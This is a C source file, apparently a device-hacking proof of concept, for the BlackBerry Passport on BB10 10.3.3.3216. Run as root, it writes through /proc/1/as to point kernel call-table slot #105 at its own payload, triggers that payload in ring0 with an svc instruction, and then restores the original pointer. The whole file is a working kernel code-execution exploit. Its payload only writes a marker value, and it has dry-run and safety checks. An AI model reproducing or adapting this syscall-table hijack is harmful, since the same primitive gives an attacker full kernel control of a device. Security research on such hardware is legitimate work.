/*
 * phase1 - reversible ring0 proof for the retail Passport (BB10 10.3.3.3216).
 *
 * Retargets kernel call-table slot #105 (__KER_POWER_SPARE4) at a payload in
 * this binary's own ARM .text, invokes it with `mov r12,#105; svc #0x51`, and
 * restores the original pointer. The payload writes 0x0BADF00D into the kernel
 * data cell at 0xfe218000.
 *
 * Run as uid 0 on the device, e.g.
 *   echo "cd /accounts/devuser && ./phase1" | /base/bin/__root
 *
 * --dry    only read/verify the slot and cell, change nothing
 * --force  proceed even if slot #105 is not the expected 0xfe1e057c
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <errno.h>
#include <fcntl.h>
#include <unistd.h>
#include <sys/types.h>

#define SLOT_VA      0xfe21151cUL   /* call table entry #105 */
#define SLOT_EXPECT  0xfe1e057cUL   /* __KER_POWER_SPARE4     */
#define CELL_VA      0xfe218000UL   /* scratch kernel data    */
#define MAGIC        0x0BADF00DUL

static int fd = -1;

static int rd32(uint64_t addr, uint32_t *out)
{
    ssize_t n = pread64(fd, out, 4, (off64_t)addr);
    if (n != 4) {
        fprintf(stderr, "pread64(%08llx): %s (errno=%d)\n",
                (unsigned long long)addr, strerror(errno), errno);
        return -1;
    }
    return 0;
}

static int wr32(uint64_t addr, uint32_t val)
{
    ssize_t n = pwrite64(fd, &val, 4, (off64_t)addr);
    if (n != 4) {
        fprintf(stderr, "pwrite64(%08llx): %s (errno=%d)\n",
                (unsigned long long)addr, strerror(errno), errno);
        return -1;
    }
    return 0;
}

/* Must run in ARM state (built with -marm): the kernel loads PC directly. */
__attribute__((noinline, used))
static void payload(void)
{
    *(volatile uint32_t *)CELL_VA = MAGIC;
}

static void trigger_ring0(void)
{
    register unsigned int r12 __asm__("r12") = 105;
    __asm__ __volatile__("svc #0x51"
                         : "+r"(r12)
                         :
                         : "memory", "cc");
}

int main(int argc, char **argv)
{
    int dry = 0, force = 0;
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--dry")) dry = 1;
        else if (!strcmp(argv[i], "--force")) force = 1;
    }

    fd = open("/proc/1/as", O_RDWR);
    if (fd < 0) {
        fprintf(stderr, "open /proc/1/as: %s (errno=%d)\n", strerror(errno), errno);
        return 1;
    }

    uint32_t slot = 0, cell_before = 0, cell_after = 0;
    if (rd32(SLOT_VA, &slot) || rd32(CELL_VA, &cell_before))
        return 1;

    uint32_t p = (uint32_t)(uintptr_t)&payload;

    printf("slot105   = %08x (expect %08x)\n", slot, SLOT_EXPECT);
    printf("cell      = %08x\n", cell_before);
    printf("payload   = %08x (bit0=%u)\n", p, (unsigned)(p & 1u));

    if (slot != SLOT_EXPECT && !force) {
        fprintf(stderr, "slot mismatch - refusing (use --force only if the kernel changed)\n");
        return 3;
    }
    if (p & 1u) {
        fprintf(stderr, "payload is Thumb (bit0 set) - rebuild with -marm\n");
        return 3;
    }
    if (dry) {
        printf("dry run: no changes\n");
        return 0;
    }

    printf("writing slot105 -> payload ...\n");
    if (wr32(SLOT_VA, p)) return 1;
    if (rd32(SLOT_VA, &slot)) return 1;
    printf("slot105   = %08x (armed)\n", slot);

    printf("entering ring0 (svc #0x51, r12=105) ...\n");
    fflush(stdout);
    trigger_ring0();

    int rc = 0;
    if (rd32(SLOT_VA, &slot)) rc = 1;
    if (rd32(CELL_VA, &cell_after)) rc = 1;

    printf("returned; slot105 = %08x, cell = %08x\n", slot, cell_after);

    if (wr32(SLOT_VA, SLOT_EXPECT)) rc = 1;
    if (rd32(SLOT_VA, &slot)) rc = 1;
    printf("restored; slot105 = %08x\n", slot);

    if (cell_after == MAGIC)
        printf("RING0 OK: payload wrote %08x\n", MAGIC);
    else {
        printf("RING0 FAILED: expected %08x\n", MAGIC);
        rc = 4;
    }

    close(fd);
    return rc;
}
